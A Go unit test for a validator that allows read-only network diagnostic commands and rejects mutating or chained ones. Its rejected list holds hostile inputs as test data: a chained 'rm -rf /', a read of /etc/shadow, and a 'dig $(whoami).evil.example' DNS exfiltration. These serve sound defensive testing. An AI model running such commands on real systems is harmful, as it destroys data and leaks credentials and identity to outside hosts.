package shellsafe

import "testing"

func TestIsReadOnlyRemoteNetDiag(t *testing.T) {
	allowed := []string{
		"ip addr",
		"ip -br -4 addr show",
		"ip route get 8.8.8.8",
		"ip neigh show",
		"ip netns list",
		"ss -tunap",
		"nft list ruleset",
		"iptables -S INPUT",
		"ip6tables -L -n -v",
		"wg show",
		"wg show wg0",
		"dig +short example.com A",
		"traceroute -n 1.1.1.1",
		"ping -c 3 1.1.1.1",
		"mtr -r -c 5 1.1.1.1",
		"journalctl --no-pager -u sshd -n 50",
		"show running-config",
		"show ip route",
		"show bgp summary",
		"show interfaces status",
		"show access-lists",
		"show configuration",
	}
	for _, cmd := range allowed {
		if !IsReadOnlyRemoteNetDiag(cmd) {
			t.Errorf("expected read-only netdiag command to be allowed: %q", cmd)
		}
	}

	rejected := []string{
		"",
		"ip addr add 10.0.0.1/24 dev eth0",
		"ip route flush table main",
		"ip route del default",
		"ss -K dst 10.0.0.1",
		"nft flush ruleset",
		"iptables -F",
		"iptables -A INPUT -j ACCEPT",
		"wg set wg0 listen-port 51821",
		"ping 1.1.1.1",
		"mtr 1.1.1.1",
		"journalctl --no-pager --vacuum-time=1d",
		"ip addr; rm -rf /",
		"ip addr && cat /etc/shadow",
		"show running-config | tee /tmp/out",
		"dig $(whoami).evil.example",
		"ip route > /tmp/routes",
		"configure terminal",
		"reload",
	}
	for _, cmd := range rejected {
		if IsReadOnlyRemoteNetDiag(cmd) {
			t.Errorf("expected mutating or chained command to be rejected: %q", cmd)
		}
	}
}
